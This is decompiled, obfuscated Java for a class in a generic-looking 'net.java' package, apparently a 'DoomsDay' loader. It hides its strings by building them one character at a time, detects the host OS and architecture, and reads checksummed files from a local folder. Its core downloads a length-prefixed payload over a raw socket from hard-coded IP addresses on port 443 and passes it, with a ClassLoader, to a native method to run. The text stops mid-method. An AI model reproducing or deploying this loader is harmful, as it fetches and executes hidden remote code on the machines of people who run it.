package net.java;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.InputStream;
import java.io.RandomAccessFile;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.SocketChannel;
import java.util.Arrays;
import java.util.Map;
import java.util.zip.CRC32;
import net.java.g;

/*
 * Duplicate member names detected
 */
public class l {
    private static String d;
    private static final int a;
    private static final int b;
    public static Map a;
    public static String a;
    public static String b;
    public static String c;
    public static long a;
    public static long b;
    public static long c;
    private static volatile boolean a;
    private byte[] a;
    private int c;
    private int d;
    private int e;
    private byte[] b;
    private int f;
    private int g;
    private int h;
    private byte[] c;
    private int i;
    private int j;
    private int k;
    private int l;
    private short[][] a;
    private short[] a = new short[192];
    private short[] b;
    private short[] c;
    private short[] d;
    private short[] e;
    private short[] f;
    private short[][] b = new short[12];
    private short[] g;
    private short[] h;
    private short[] i;
    private short[][] c = new short[12];
    private short[][] d = new short[12];
    private short[] j;
    private int m = 0;
    private short[] k;
    private short[][] e = new short[12];
    private short[][] f = new short[192];
    private short[] l;
    private int n = 0;
    private int o = -1;
    private int p = -1;
    private int q;

    /*
     * Unable to fully structure code
     */
    static {
        block6: {
            block8: {
                block7: {
                    block5: {
                        var2 = new StringBuilder();
                        var2.append('U');
                        var2.append('T');
                        var2.append('F');
                        var2.append('-');
                        var2.append('8');
                        net.java.l.d = var2.toString();
                        net.java.l.a = System.getProperties();
                        var0_1 = -1;
                        var1_2 = null;
                        var2 = null;
                        var3_3 = null;
                        for (Map.Entry<K, V> var4_5 : net.java.l.a.entrySet()) {
                            var6_7 = var4_5.getKey().hashCode();
                            var4_5 = var4_5.getValue();
                            if (var6_7 == -1228098475) {
                                var1_2 = var4_5.toString().toLowerCase();
                                continue;
                            }
                            if (var6_7 == 1174476494) {
                                var2 = var4_5.toString().toLowerCase();
                                continue;
                            }
                            if (var6_7 != -1228469728) continue;
                            var3_3 = var4_5.toString().toLowerCase();
                        }
                        if (var2 == null) break block5;
                        v0 = var2;
                        var2 = new StringBuilder();
                        var2.append('a');
                        var2.append('n');
                        var2.append('d');
                        var2.append('r');
                        var2.append('o');
                        var2.append('i');
                        var2.append('d');
                        if (!v0.contains(var2.toString())) break block5;
                        var0_1 = 3;
                        break block6;
                    }
                    if (var1_2 == null) break block6;
                    var2 = new StringBuilder();
                    var2.append('w');
                    var2.append('i');
                    var2.append('n');
                    if (!var1_2.contains(var2.toString())) break block7;
                    var0_1 = 0;
                    break block6;
                }
                var2 = new StringBuilder();
                var2.append('l');
                var2.append('i');
                var2.append('n');
                var2.append('u');
                var2.append('x');
                if (!var1_2.contains(var2.toString())) break block8;
                var0_1 = 1;
                break block6;
            }
            var2 = new StringBuilder();
            var2.append('m');
            var2.append('a');
            var2.append('c');
            if (var1_2.contains(var2.toString())) ** GOTO lbl-1000
            var2 = new StringBuilder();
            var2.append('o');
            var2.append('s');
            var2.append('x');
            if (var1_2.contains(var2.toString())) ** GOTO lbl-1000
            var2 = new StringBuilder();
            var2.append('o');
            var2.append('s');
            var2.append(' ');
            var2.append('x');
            if (var1_2.contains(var2.toString())) lbl-1000:
            // 3 sources

            {
                var0_1 = 2;
            } else {
                var0_1 = -1;
            }
        }
        net.java.l.b = var0_1;
        var4_6 = var3_3.hashCode();
        net.java.l.a = var4_6 == 93084186 || var4_6 == -1221096139 ? 2 : (var4_6 == -806050265 || var4_6 == 92926582 ? 0 : (var4_6 == 117110 || var4_6 == -806050360 || var4_6 == 3178856 || var4_6 == 3179817 || var4_6 == 3180778 || var4_6 == 3181739 ? 1 : -1));
    }

    public static native Object n(Object var0);

    public static int a(Object objectArray) {
        objectArray = objectArray;
        byte[] byArray = (byte[])objectArray[0];
        int n = (Integer)objectArray[1];
        byte[] byArray2 = (byte[])objectArray[2];
        objectArray = byArray2;
        if (byArray2.length == 0) {
            return -1;
        }
        n -= objectArray.length;
        int n2 = 0;
        while (n2 <= n) {
            block4: {
                int n3 = 0;
                while (n3 < objectArray.length) {
                    if (objectArray[n3] == byArray[n2 + n3]) {
                        ++n3;
                        continue;
                    }
                    break block4;
                }
                return n2;
            }
            ++n2;
        }
        return -1;
    }

    public static int a(Object object, Object object2) {
        object = (byte[])object;
        object2 = (byte[])object2;
        int n = ((Object)object).length;
        if (((Object)object2).length == 0) {
            return -1;
        }
        n -= ((Object)object2).length;
        int n2 = 0;
        while (n2 <= n) {
            block4: {
                int n3 = 0;
                while (n3 < ((Object)object2).length) {
                    if (object2[n3] == object[n2 + n3]) {
                        ++n3;
                        continue;
                    }
                    break block4;
                }
                return n2;
            }
            ++n2;
        }
        return -1;
    }

    private static boolean a(char c) {
        if (c >= '0' && c <= '9') {
            return true;
        }
        if (c >= 'A' && c <= 'F') {
            return true;
        }
        return c >= 'a' && c <= 'f';
    }

    private static byte[] a(byte[] byArray, byte[] byArray2) {
        byte[] byArray3 = null;
        int n = net.java.l.a((Object)byArray, (Object)byArray2);
        if (n >= 0) {
            int n2 = byArray.length;
            int n3 = n;
            while (n3 < byArray.length) {
                if (byArray[n3] == 32) {
                    n2 = n3;
                    break;
                }
                ++n3;
            }
            if (n2 > 0) {
                byArray3 = net.java.l.a(byArray, n + byArray2.length, n2);
                byArray = byArray3;
                byArray2 = new byte[byArray3.length];
                n = 0;
                n2 = 0;
                while (n2 < byArray.length) {
                    char c = (char)byArray[n2];
                    n3 = c;
                    if (c == '\\') {
                        if (n2 + 3 >= byArray.length) break;
                        if (byArray[n2 + 1] == 120 && net.java.l.a((char)byArray[n2 + 2]) && net.java.l.a((char)byArray[n2 + 3])) {
                            int n4 = n++;
                            byte by = byArray[n2 + 3];
                            n3 = byArray[n2 + 2];
                            char c2 = '\u0000';
                            char c3 = '\u0000';
                            if (n3 >= 48 && n3 <= 57) {
                                c2 = (char)(n3 - 48);
                            }
                            if (n3 >= 65 && n3 <= 70) {
                                c2 = (char)(n3 - 65 + 10);
                            }
                            if (n3 >= 97 && n3 <= 102) {
                                c2 = (char)(n3 - 97 + 10);
                            }
                            if (by >= 48 && by <= 57) {
                                c3 = (char)(by - 48);
                            }
                            if (by >= 65 && by <= 70) {
                                c3 = (char)(by - 65 + 10);
                            }
                            if (by >= 97 && by <= 102) {
                                c3 = (char)(by - 97 + 10);
                            }
                            byArray2[n4] = (byte)(c2 << 4 | c3);
                        }
                        n2 += 3;
                    } else {
                        byArray2[n++] = (byte)n3;
                    }
                    ++n2;
                }
                byte[] byArray4 = net.java.l.a(byArray2, n);
                n3 = 0;
                while (n3 < byArray2.length) {
                    byArray2[n3] = 0;
                    ++n3;
                }
                byte[] byArray5 = byArray4;
                int n5 = 0;
                while (n5 < byArray3.length) {
                    byArray3[n5] = 0;
                    ++n5;
                }
                byArray3 = byArray5;
            }
        }
        return byArray3;
    }

    public static void a(Object object) {
        if (a) {
            return;
        }
        a = true;
        object = object;
        byte[] byArray = (byte[])object[0];
        Object object2 = object[1];
        int n = (Integer)object[2];
        ClassLoader classLoader = (ClassLoader)object[3];
        Object object3 = object[4];
        if ((object = (String)object[5]) != null && object.length() == 0) {
            object = null;
        }
        Object object4 = null;
        Object object5 = null;
        if (byArray != null) {
            object5 = byArray;
            byte[] byArray2 = new byte[]{45, 45, 100, 111, 111, 109, 115, 100, 97, 121, 118, 101, 114, 115, 105, 111, 110, 61};
            object5 = net.java.l.a((byte[])object5, byArray2);
            int n2 = 0;
            while (n2 < 18) {
                byArray2[n2] = 0;
                ++n2;
            }
            object4 = object5;
            object5 = byArray;
            byArray2 = new byte[]{45, 45, 99, 111, 110, 102, 105, 103, 115, 116, 111, 114, 97, 103, 101, 61};
            object5 = net.java.l.a((byte[])object5, byArray2);
            n2 = 0;
            while (n2 < 16) {
                byArray2[n2] = 0;
                ++n2;
            }
        }
        if (net.java.l.d() && object5 == null && (n == 6 || n == 5)) {
            object5 = new byte[]{36, 100, 101, 102, 97, 117, 108, 116, 36};
            if (byArray == null) {
                byArray = new byte[]{45, 45, 99, 111, 110, 102, 105, 103, 115, 116, 111, 114, 97, 103, 101, 61, 36, 100, 101, 102, 97, 117, 108, 116, 36};
            }
        }
        byte[] byArray3 = (byte[])net.java.l.a(new Object[]{object, n, object4, object5});
        object = byArray3;
        if (byArray3 != null) {
            try {
                if (!net.java.g.a()) {
                    throw new RuntimeException();
                }
                Object[] objectArray = new Object[8];
                object4 = objectArray;
                objectArray[0] = new long[1];
                object4[1] = new long[]{n};
                object4[2] = byArray;
                object4[3] = object2;
                object4[4] = object;
                object4[5] = null;
                object4[6] = classLoader;
                object4[7] = object3;
                net.java.l.n(object4);
                int n3 = 0;
                while (n3 < ((Object[])object).length) {
                    object[n3] = false;
                    ++n3;
                }
                return;
            }
            catch (Throwable throwable) {
                StringBuilder stringBuilder = new StringBuilder();
                object5 = stringBuilder;
                stringBuilder.append('E');
                ((StringBuilder)object5).append('r');
                ((StringBuilder)object5).append('r');
                ((StringBuilder)object5).append('o');
                ((StringBuilder)object5).append('r');
                ((StringBuilder)object5).append(' ');
                ((StringBuilder)object5).append('l');
                ((StringBuilder)object5).append('o');
                ((StringBuilder)object5).append('a');
                ((StringBuilder)object5).append('d');
                ((StringBuilder)object5).append(' ');
                ((StringBuilder)object5).append('D');
                ((StringBuilder)object5).append('o');
                ((StringBuilder)object5).append('o');
                ((StringBuilder)object5).append('m');
                ((StringBuilder)object5).append('s');
                ((StringBuilder)object5).append('D');
                ((StringBuilder)object5).append('a');
                ((StringBuilder)object5).append('y');
                System.out.println(((StringBuilder)object5).toString());
                throwable.printStackTrace();
                return;
            }
        }
        StringBuilder stringBuilder = new StringBuilder();
        object5 = stringBuilder;
        stringBuilder.append('E');
        ((StringBuilder)object5).append('r');
        ((StringBuilder)object5).append('r');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('r');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('l');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('a');
        ((StringBuilder)object5).append('d');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('D');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('m');
        ((StringBuilder)object5).append('s');
        ((StringBuilder)object5).append('D');
        ((StringBuilder)object5).append('a');
        ((StringBuilder)object5).append('y');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('-');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('u');
        ((StringBuilder)object5).append('p');
        ((StringBuilder)object5).append('d');
        ((StringBuilder)object5).append('a');
        ((StringBuilder)object5).append('t');
        ((StringBuilder)object5).append('e');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('n');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('t');
        ((StringBuilder)object5).append(' ');
        ((StringBuilder)object5).append('f');
        ((StringBuilder)object5).append('o');
        ((StringBuilder)object5).append('u');
        ((StringBuilder)object5).append('n');
        ((StringBuilder)object5).append('d');
        System.out.println(((StringBuilder)object5).toString());
    }

    private static Object a(Object objectArray) {
        Object[] objectArray2;
        StringBuilder stringBuilder;
        byte[] byArray;
        objectArray = objectArray;
        String string = (String)objectArray[0];
        int n = (Integer)objectArray[1];
        byte[] byArray2 = (byte[])objectArray[2];
        objectArray = (byte[])objectArray[3];
        if (string != null && byArray2 == null) {
            try {
                byArray = net.java.l.a(string, null);
                if (byArray != null) {
                    return byArray;
                }
            }
            catch (Throwable throwable) {
                stringBuilder = new StringBuilder();
                stringBuilder.append('S');
                stringBuilder.append('t');
                stringBuilder.append('o');
                stringBuilder.append('r');
                stringBuilder.append('e');
                stringBuilder.append('d');
                stringBuilder.append(' ');
                stringBuilder.append('1');
                System.out.println(stringBuilder.toString());
                throwable.printStackTrace();
            }
        }
        if (Arrays.equals(byArray = new byte[]{36, 108, 97, 116, 101, 115, 116, 36}, byArray2)) {
            byArray2 = null;
        }
        int n2 = 0;
        while (n2 < 8) {
            byArray[n2] = 0;
            ++n2;
        }
        if ((net.java.l.c() && net.java.l.g() || net.java.l.d()) && (n == 4 || n == 12)) {
            objectArray2 = (byte[])net.java.l.a(net.java.l.a(objectArray), (Object)byArray2);
            if (objectArray2 == null) {
                objectArray2 = (byte[])net.java.l.b((Object)byArray2);
            }
        } else {
            objectArray2 = (byte[])net.java.l.b((Object)byArray2);
            if (objectArray2 == null) {
                objectArray2 = (byte[])net.java.l.a(net.java.l.a(objectArray), (Object)byArray2);
            }
        }
        if (objectArray2 == null && string != null) {
            try {
                byte[] byArray3 = net.java.l.a(string, null);
                objectArray = byArray3;
                if (byArray3 != null) {
                    objectArray2 = objectArray;
                }
            }
            catch (Throwable throwable) {
                stringBuilder = new StringBuilder();
                stringBuilder.append('S');
                stringBuilder.append('t');
                stringBuilder.append('o');
                stringBuilder.append('r');
                stringBuilder.append('e');
                stringBuilder.append('d');
                stringBuilder.append(' ');
                stringBuilder.append('2');
                System.out.println(stringBuilder.toString());
                throwable.printStackTrace();
            }
        }
        if (n == 1 || n == 12) {
            try {
                if (string != null) {
                    byte[] byArray4 = net.java.l.a(string, null);
                    objectArray = byArray4;
                    if (byArray4 != null && objectArray2 != null && net.java.l.a((byte[])objectArray) > net.java.l.a(objectArray2)) {
                        objectArray2 = objectArray;
                    }
                }
            }
            catch (Throwable throwable) {
                stringBuilder = new StringBuilder();
                stringBuilder.append('S');
                stringBuilder.append('t');
                stringBuilder.append('o');
                stringBuilder.append('r');
                stringBuilder.append('e');
                stringBuilder.append('d');
                stringBuilder.append(' ');
                stringBuilder.append('3');
                System.out.println(stringBuilder.toString());
                throwable.printStackTrace();
            }
        }
        return objectArray2;
    }

    private static String a(Object object) {
        String string = null;
        if (object != null && object instanceof byte[]) {
            byte[] byArray = new byte[]{36, 100, 101, 102, 97, 117, 108, 116, 36};
            if (!Arrays.equals(byArray, (byte[])object)) {
                try {
                    string = new String((byte[])object, d);
                }
                catch (Throwable throwable) {}
            }
            int n = 0;
            while (n < 9) {
                byArray[n] = 0;
                ++n;
            }
        }
        if (string == null) {
            object = new StringBuilder();
            ((StringBuilder)object).append('d');
            ((StringBuilder)object).append('o');
            ((StringBuilder)object).append('o');
            ((StringBuilder)object).append('m');
            ((StringBuilder)object).append('s');
            ((StringBuilder)object).append('d');
            ((StringBuilder)object).append('a');
            ((StringBuilder)object).append('y');
            string = new File(((StringBuilder)object).toString()).getAbsolutePath();
        }
        return string;
    }

    /*
     * Unable to fully structure code
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    private static Object b(Object var0) {
        block20: {
            block19: {
                v0 = new byte[4];
                v0[0] = -91;
                v0[1] = 22;
                v0[2] = -60;
                var1_1 = v0;
                v1 = new byte[16];
                v1[0] = 42;
                v1[1] = 3;
                v1[2] = -80;
                v1[3] = -64;
                v1[5] = 2;
                v1[7] = -48;
                v1[12] = 20;
                v1[13] = 44;
                v1[14] = -32;
                v1[15] = 1;
                var2_2 = v1;
                if (var0 == null) break block19;
                var3_3 /* !! */  = new byte[]{};
                if (var0 instanceof byte[]) {
                    var3_3 /* !! */  = (byte[])((byte[])var0).clone();
                } else if (var0 instanceof String) {
                    try {
                        var3_3 /* !! */  = ((String)var0).getBytes(net.java.l.d);
                    }
                    catch (Throwable v2) {}
                }
                v3 = new byte[8 + var3_3 /* !! */ .length];
                var0 = v3;
                v3[0] = 22;
                var0[1] = 3;
                var0[2] = 100;
                var0[3] = (byte)var3_3 /* !! */ .length;
                var4_5 = 0;
                if (true) ** GOTO lbl46
            }
            v4 = new byte[8];
            v4[0] = 22;
            v4[1] = 3;
            v4[2] = 100;
            var0 = v4;
            break block20;
            do {
                var0[var4_5 + 8] = var3_3 /* !! */ [var4_5];
                ++var4_5;
lbl46:
                // 2 sources

            } while (var4_5 < var3_3 /* !! */ .length);
        }
        try {
            var3_3 /* !! */  = (byte[])SocketChannel.open();
            try {
                var3_3 /* !! */ .connect(new InetSocketAddress(InetAddress.getByAddress(var1_1), 443));
            }
            catch (Throwable v5) {
                var3_3 /* !! */ .connect(new InetSocketAddress(InetAddress.getByAddress(var2_2), 443));
            }
            var4_6 = ByteBuffer.allocateDirect(((Object)var0).length);
            var4_6.put((byte[])var0);
            var4_6.position(0);
            var3_3 /* !! */ .write((ByteBuffer)var4_6);
            var4_6.position(0);
            v6 = var4_6;
            v6.put(new byte[v6.limit()]);
            var4_6 = ByteBuffer.allocateDirect(4);
            var3_3 /* !! */ .read((ByteBuffer)var4_6);
            var5_11 = 0 | (var4_6.get(0) & 255) << 24 | (var4_6.get(1) & 255) << 16 | (var4_6.get(2) & 255) << 8 | var4_6.get(3) & 255;
            if (var5_11 <= 0) {
                var3_3 /* !! */ .close();
            }
            var4_6.position(0);
            v7 = var4_6;
            v7.put(new byte[v7.limit()]);
            var4_6 = new byte[var5_11];
            var6_12 = ByteBuffer.allocateDirect(16384);
            var7_13 = 0;
            while (var7_13 < var5_11 && (var8_14 = var3_3 /* !! */ .read(var6_12)) >= 0) {
                var6_12.position(0);
                var6_12.get((byte[])var4_6, var7_13, var8_14);
                var6_12.clear();
                var7_13 += var8_14;
            }
            var3_3 /* !! */ .close();
            var6_12.position(0);
            v8 = var6_12;
            v8.put(new byte[v8.limit()]);
            var3_3 /* !! */  = var4_6;
            return var3_3 /* !! */ ;
        }
        catch (Exception v9) {
            v9.printStackTrace();
        }
        finally {
            var4_9 = 0;
            ** while (var4_9 < ((Object)var0).length)
        }
lbl-1000:
        // 1 sources

        {
            var0[var4_9] = false;
            ++var4_9;
            continue;
        }
lbl108:
        // 1 sources

        var4_9 = 0;
        while (var4_9 < 4) {
            var1_1[var4_9] = 0;
            ++var4_9;
        }
        var4_9 = 0;
        while (var4_9 < 16) {
            var2_2[var4_9] = 0;
            ++var4_9;
        }
        return null;
    }

    private static byte[] a(String object, String object2) {
        InputStream inputStream;
        block5: {
            inputStream = l.class.getResourceAsStream((String)object);
            if (inputStream != null) break block5;
            if (object2 != null) {
                return (byte[])net.java.l.b(object2);
            }
            return null;
        }
        try {
            int n;
            object2 = new byte[16384];
            object = new ByteArrayOutputStream(inputStream.available());
            while ((n = inputStream.read((byte[])object2)) != -1) {
                ((ByteArrayOutputStream)object).write((byte[])object2, 0, n);
            }
            inputStream.close();
            return ((ByteArrayOutputStream)object).toByteArray();
        }
        catch (Exception exception) {
            throw new RuntimeException(exception);
        }
    }

    private static Object a(Object object, Object object2) {
        int n;
        ByteArrayOutputStream byteArrayOutputStream;
        byte[] byArray;
        byte[] byArray2;
        block11: {
            object = object instanceof String ? new File((String)object) : (File)object;
            byArray2 = null;
            byArray = null;
            byteArrayOutputStream = null;
            n = 0;
            object = object.listFiles();
            if (object != null) break block11;
            return null;
        }
        try {
            int n2 = 0;
            while (n2 < ((File[])object).length) {
                block12: {
                    Object object3;
                    block14: {
                        int n3;
                        block13: {
                            String string = object[n2].getName();
                            if (string.length() <= 8 || string.length() >= 20 || (n3 = net.java.l.a(string)) <= 0) break block12;
                            if (byteArrayOutputStream == null) {
                                byteArrayOutputStream = new ByteArrayOutputStream(0x140000);
                            }
                            if (byArray2 == null) {
                                byArray2 = new byte[65536];
                            }
                            byteArrayOutputStream.reset();
                            File file = object[n2];
                            object3 = new StringBuilder();
                            ((StringBuilder)object3).append('r');
                            object3 = new RandomAccessFile(file, ((StringBuilder)object3).toString());
                            if (object2 == null) break block13;
                            byte[] byArray3 = new byte[64];
                            ((RandomAccessFile)object3).readFully(byArray3);
                            if (!Arrays.equals(net.java.l.c(byArray3), (byte[])object2)) break block14;
                            byteArrayOutputStream.write(byArray3);
                        }
                        if (n3 > n) {
                            int n4;
                            while ((n4 = ((RandomAccessFile)object3).read(byArray2)) >= 0) {
                                byteArrayOutputStream.write(byArray2, 0, n4);
                            }
                            byArray = byteArrayOutputStream.toByteArray();
                            n = n3;
                        }
                    }
                    ((RandomAccessFile)object3).close();
                }
                ++n2;
            }
        }
        catch (Throwable throwable) {
            throwable.printStackTrace();
        }
        return byArray;
    }

    public static void b(Object object) {
        try {
            Object[] objectArray = (Object[])object;
            object = (File)objectArray[0];
            objectArray = (byte[])objectArray[1];
            Object object2 = object;
            object = new StringBuilder();
            ((StringBuilder)object).append('r');
            ((StringBuilder)object).append('w');
            object = new RandomAccessFile((File)object2, ((StringBuilder)object).toString());
            ((RandomAccessFile)object).write((byte[])objectArray);
            ((RandomAccessFile)object).close();
            return;
        }
        catch (Throwable throwable) {
            return;
        }
    }

    private static byte[] c(byte[] byArray) {
        byArray = (byte[])byArray.clone();
        int n = 0;
        int n2 = 6;
        while (n2 < 64) {
            int n3 = n2;
            byArray[n3] = (byte)(byArray[n3] ^ 0x47);
            if (byArray[n2] == 0 && n == 0) {
                n = n2;
            }
            ++n2;
        }
        if (n == 0) {
            n = 64;
        }
        return net.java.l.a(byArray, 6, n);
    }

    private static int a(byte[] byArray) {
        return 0 + ((byArray[0] & 0xFF) << 24) + ((byArray[1] & 0xFF) << 16) + ((byArray[2] & 0xFF) << 8) + (byArray[3] & 0xFF);
    }

    private static int a(String object) {
        block12: {
            long l2;
            if (object == null) {
                StringBuilder stringBuilder = new StringBuilder();
                stringBuilder.append('n');
                stringBuilder.append('u');
                stringBuilder.append('l');
                stringBuilder.append('l');
                throw new NumberFormatException(stringBuilder.toString());
            }
            int n = ((String)object).length();
            if (n > 0) {
                if (((String)object).charAt(0) == '-') {
                    StringBuilder stringBuilder = new StringBuilder();
                    stringBuilder.append('I');
                    stringBuilder.append('l');
                    stringBuilder.append('l');
                    stringBuilder.append('e');
                    stringBuilder.append('g');
                    stringBuilder.append('a');
                    stringBuilder.append('l');
                    stringBuilder.append(' ');
                    stringBuilder.append('l');
                    stringBuilder.append('e');
                    stringBuilder.append('a');
                    stringBuilder.append('d');
                    stringBuilder.append('i');
                    stringBuilder.append('n');
                    stringBuilder.append('g');
                    stringBuilder.append(' ');
                    stringBuilder.append('m');
                    stringBuilder.append('i');
                    stringBuilder.append('n');
                    stringBuilder.append('u');
                    stringBuilder.append('s');
                    stringBuilder.append(' ');
                    stringBuilder.append('s');
                    stringBuilder.append('i');
                    stringBuilder.append('g');
                    stringBuilder.append('n');
                    stringBuilder.append(' ');
                    stringBuilder.append('o');
                    stringBuilder.append('n');
                    stringBuilder.append(' ');
                    stringBuilder.append('u');
                    stringBuilder.append('n');
                    stringBuilder.append('s');
                    stringBuilder.append('i');
                    stringBuilder.append('g');
                    stringBuilder.append('n');
                    stringBuilder.append('e');
                    stringBuilder.append('d');
                    stringBuilder.append(' ');
                    stringBuilder.append('s');
                    stringBuilder.append('t');
                    stringBuilder.append('r');
                    stringBuilder.append('i');
                    stringBuilder.append('n');
                    stringBuilder.append('g');
                    stringBuilder.append(' ');
                    stringBuilder.append('%');
                    stringBuilder.append('s');
                    stringBuilder.append('.');
                    throw new NumberFormatException(String.format(stringBuilder.toString(), object));
                }
                if (n <= 12) {
                    l2 = Long.parseLong((String)object, 32);
                } else {
                    long l3 = Long.parseLong(((String)object).substring(0, n - 1), 32);
                    if ((n = Character.digit(((String)object).charAt(n - 1), 32)) < 0) {
                        StringBuilder stringBuilder = new StringBuilder();
                        stringBuilder.append('B');
                        stringBuilder.append('a');
                        stringBuilder.append('d');
                        stringBuilder.append(' ');
                        stringBuilder.append('d');
                        stringBuilder.append('i');
                        stringBuilder.append('g');
                        stringBuilder.append('i');
                        stringBuilder.append('t');
                        stringBuilder.append(' ');
                        stringBuilder.append('a');
                        stringBuilder.append('t');
                        stringBuilder.append(' ');
                        stringBuilder.append('e');
                        stringBuilder.append('n');
                        stringBuilder.append('d');
                        stringBuilder.append(' ');
                        stringBuilder.append('o');
                        stringBuilder.append('f');
                        stringBuilder.append(' ');
                        throw new NumberFormatException(stringBuilder.toString() + (String)object);
                    }
                    long l4 = (l3 << 5) + (long)n;
                    long l5 = l4 + Long.MIN_VALUE;
                    long l6 = l3 + Long.MIN_VALUE;
                    if ((l5 < l6 ? -1 : (l5 == l6 ? 0 : 1)) < 0) {
                        StringBuilder stringBuilder = new StringBuilder();
                        stringBuilder.append('S');
                        stringBuilder.append('t');
                        stringBuilder.append('r');
                        stringBuilder.append('i');
                        stringBuilder.append('n');
                        stringBuilder.append('g');
                        stringBuilder.append(' ');
                        stringBuilder.append('v');
                        stringBuilder.append('a');
                        stringBuilder.append('l');
                        stringBuilder.append('u');
                        stringBuilder.append('e');
                        stringBuilder.append(' ');
                        stringBuilder.append('%');
                        stringBuilder.append('s');
                        stringBuilder.append(' ');
                        stringBuilder.append('e');
                        stringBuilder.append('x');
                        stringBuilder.append('c');
                        stringBuilder.append('e');
                        stringBuilder.append('e');
                        stringBuilder.append('d');
                        stringBuilder.append('s');
                        stringBuilder.append(' ');
                        stringBuilder.append('r');
                        stringBuilder.append('a');
                        stringBuilder.append('n');
                        stringBuilder.append('g');
                        stringBuilder.append('e');
                        stringBuilder.append(' ');
                        stringBuilder.append('o');
                        stringBuilder.append('f');
                        stringBuilder.append(' ');
                        stringBuilder.append('u');
                        stringBuilder.append('n');
                        stringBuilder.append('s');
                        stringBuilder.append('i');
                        stringBuilder.append('g');
                        stringBuilder.append('n');
                        stringBuilder.append('e');
                        stringBuilder.append('d');
                        stringBuilder.append(' ');
                        stringBuilder.append('l');
                        stringBuilder.append('o');
                        stringBuilder.append('n');
                        stringBuilder.append('g');
                        stringBuilder.append('.');
                        throw new NumberFormatException(String.format(stringBuilder.toString(), object));
                    }
                    l2 = l4;
                }
            } else {
                throw new IllegalArgumentException();
            }
            long l7 = l2 ^ 0x423FE7DE882BA5F9L;
            byte[] byArray = new byte[8];
            object = byArray;
            byArray[0] = (byte)(l7 >>> 56 & 0xFFL);
            object[1] = (byte)(l7 >>> 48 & 0xFFL);
            object[2] = (byte)(l7 >>> 40 & 0xFFL);
            object[3] = (byte)(l7 >>> 32 & 0xFFL);
            object[4] = (byte)(l7 >>> 24 & 0xFFL);
            object[5] = (byte)(l7 >>> 16 & 0xFFL);
            object[6] = (byte)(l7 >>> 8 & 0xFFL);
            object[7] = (byte)(l7 & 0xFFL);
            short s = (short)((short)(0 + ((object[6] & 0xFF) << 8)) + (object[7] & 0xFF));
            CRC32 cRC32 = new CRC32();
            cRC32.update((byte[])object, 0, 6);
            if ((short)cRC32.getValue() == s) break block12;
            return -2;
        }
        try {
            return 0 + ((object[1] & 0xFF) << 24) + ((object[2] & 0xFF) << 16) + ((object[3] & 0xFF) << 8) + (object[4] & 0xFF);
        }
        catch (NumberFormatException numberFormatException) {
        }
        catch (Exception exception) {
            exception.printStackTrace();
        }
        return -1;
    }

    public static final byte[] a(byte[] byArray) {
        byte[] byArray2 = new byte[byArray.length];
        int n = byArray.length;
        while (n - 1 > 0 && byArray[n - 1] == 61) {
            --n;
        }
        if (n - 1 == 0) {
            return null;
        }
        byte[] byArray3 = new byte[n * 3 / 4];
        int n2 = 0;
        while (n2 < n) {
            if (byArray[n2] == 43) {
                byArray2[n2] = 62;
            } else if (byArray[n2] == 47) {
                byArray2[n2] = 63;
            } else if (byArray[n2] < 58) {
                byArray2[n2] = (byte)(byArray[n2] + 52 - 48);
            } else if (byArray[n2] < 91) {
                byArray2[n2] = (byte)(byArray[n2] - 65);
            } else if (byArray[n2] < 123) {
                byArray2[n2] = (byte)(byArray[n2] + 26 - 97);
            }
            ++n2;
        }
        n2 = 0;
        int n3 = 0;
        while (n2 < n && n3 < byArray3.length / 3 * 3) {
            byArray3[n3++] = (byte)(byArray2[n2] << 2 & 0xFC | byArray2[n2 + 1] >>> 4 & 3);
            byArray3[n3++] = (byte)(byArray2[n2 + 1] << 4 & 0xF0 | byArray2[n2 + 2] >>> 2 & 0xF);
            byArray3[n3++] = (byte)(byArray2[n2 + 2] << 6 & 0xC0 | byArray2[n2 + 3] & 0x3F);
            n2 += 4;
        }
        if (n2 < n) {
            if (n2 < n - 2) {
                byArray3[n3++] = (byte)(byArray2[n2] << 2 & 0xFC | byArray2[n2 + 1] >>> 4 & 3);
                byArray3[n3] = (byte)(byArray2[n2 + 1] << 4 & 0xF0 | byArray2[n2 + 2] >>> 2 & 0xF);
            } else if (n2 < n - 1) {
                byArray3[n3] = (byte)(byArray2[n2] << 2 & 0xFC | byArray2[n2 + 1] >>> 4 & 3);
            }
        }
        return byArray3;
    }

    public static boolean a() {
        return b == 0;
    }

    public static boolean b() {
        return b == 2;
    }

    public static boolean c() {
        return b == 1;
    }

    public static boolean d() {
        return b == 3;
    }

    public static boolean e() {
        return a == 1;
    }

    public static boolean f() {
        return a == 0;
    }

    public static boolean g() {
        return a == 2;
    }

    private void a() {
        this.b();
        this.b = null;
    }

    private void b() {
        int n = this.c - this.e;
        if (n == 0) {
            return;
        }
        int n2 = 0;
        while (n2 < n) {
            this.b[n2 + this.f] = this.a[this.e + n2];
            ++n2;
        }
        this.f += n;
        if (this.c >= this.d) {
            this.c = 0;
        }
        this.e = this.c;
    }

    private byte a(int n) {
        if ((n = this.c - n - 1) < 0) {
            n += this.d;
        }
        return this.a[n];
    }

    private int a() {
        return this.c[this.i++] & 0xFF;
    }

    private int a(Object object, int n) {
        short[] sArray = (short[])object;
        object = sArray;
        short s = sArray[n];
        int n2 = (this.g >>> 11) * s;
        if ((this.h ^ Integer.MIN_VALUE) < (n2 ^ Integer.MIN_VALUE)) {
            this.g = n2;
            object[n] = (short)(s + (2048 - s >>> 5));
            if ((this.g & 0xFF000000) == 0) {
                this.h = this.h << 8 | this.a();
                this.g <<= 8;
            }
            return 0;
        }
        this.g -= n2;
        this.h -= n2;
        short s2 = s;
        object[n] = (short)(s2 - (s2 >>> 5));
        if ((this.g & 0xFF000000) == 0) {
            this.h = this.h << 8 | this.a();
            this.g <<= 8;
        }
        return 1;
    }

    private static void c(Object object) {
